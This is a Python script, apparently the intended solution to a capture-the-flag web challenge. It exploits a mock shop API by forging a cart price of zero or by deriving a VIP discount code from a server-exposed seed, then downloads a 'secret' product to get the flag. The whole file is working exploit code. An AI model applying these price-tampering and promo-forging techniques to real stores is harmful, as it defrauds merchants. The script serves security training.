#!/usr/bin/env python3
import argparse
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar


def b36(n: int) -> str:
    if n == 0:
        return "0"
    alphabet = "0123456789abcdefghijklmnopqrstuvwxyz"
    out = ""
    while n:
        out = alphabet[n % 36] + out
        n //= 36
    return out


def derive_promo(seed: str) -> str:
    n = 0
    for ch in seed:
        n = (n * 31 + ord(ch)) & 0xFFFFFFFF
    n = (n ^ 0xA5A5A5A5) & 0xFFFFFFFF
    return "VIP-" + b36(n).upper()


class Client:
    def __init__(self, base_url: str, verbose: bool = False):
        self.base_url = base_url.rstrip("/")
        self.verbose = verbose
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(CookieJar())
        )

    def request(self, method: str, path: str, body=None):
        url = self.base_url + path
        data = None
        headers = {"User-Agent": "antinrml-intended-solver/1.0"}
        if body is not None:
            data = json.dumps(body).encode()
            headers["Content-Type"] = "application/json"
        req = urllib.request.Request(url, data=data, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=10) as resp:
                raw = resp.read()
        except urllib.error.HTTPError as exc:
            raw = exc.read()
            try:
                detail = json.loads(raw.decode())
            except Exception:
                detail = raw.decode(errors="replace")
            raise RuntimeError(f"{method} {path} failed: HTTP {exc.code}: {detail}") from exc

        if self.verbose:
            print(f"[debug] {method} {path} -> {raw[:200]!r}", file=sys.stderr)
        if not raw:
            return None
        return json.loads(raw.decode())

    def get(self, path: str):
        return self.request("GET", path)

    def post(self, path: str, body):
        return self.request("POST", path, body)


def main():
    parser = argparse.ArgumentParser(
        description="Intended solver for ANTINRML web challenge."
    )
    parser.add_argument(
        "base_url",
        help="challenge base URL, e.g. http://127.0.0.1:8087 or http://chall.domain:PORT",
    )
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default="antinrml-pass")
    parser.add_argument(
        "--free-price",
        action="store_true",
        help="use forged zero price instead of the VIP promo path",
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    username = args.username or f"buyer_{int(time.time())}"
    client = Client(args.base_url, args.verbose)

    print(f"[+] target   : {args.base_url.rstrip('/')}")
    print(f"[+] username : {username}")

    client.post("/api/auth/register", {"username": username, "password": args.password})
    products = client.get("/api/products")
    secret = next((p for p in products if "SECRET BEATS" in p["name"]), None)
    if not secret:
        raise RuntimeError("SECRET BEATS product not found")

    product_id = secret["id"]
    price = 0 if args.free_price else secret["price"]
    discount_code = ""

    if args.free_price:
        print("[+] method   : forged cart price = 0")
    else:
        seed = client.get("/api/promo/seed")["seed"]
        discount_code = derive_promo(seed)
        print(f"[+] seed     : {seed}")
        print(f"[+] vip code : {discount_code}")

    client.post(
        "/api/cart",
        {"productId": product_id, "quantity": 1, "price": price},
    )
    checkout = client.post("/api/checkout", {"discountCode": discount_code})
    print(f"[+] checkout : total={checkout['total']} balance={checkout['balance']}")

    download = client.get(f"/api/beats/{product_id}/download")
    flag = download.get("master")
    if not flag:
        raise RuntimeError(f"download response did not contain flag: {download}")

    print(f"[+] FLAG     : {flag}")


if __name__ == "__main__":
    main()
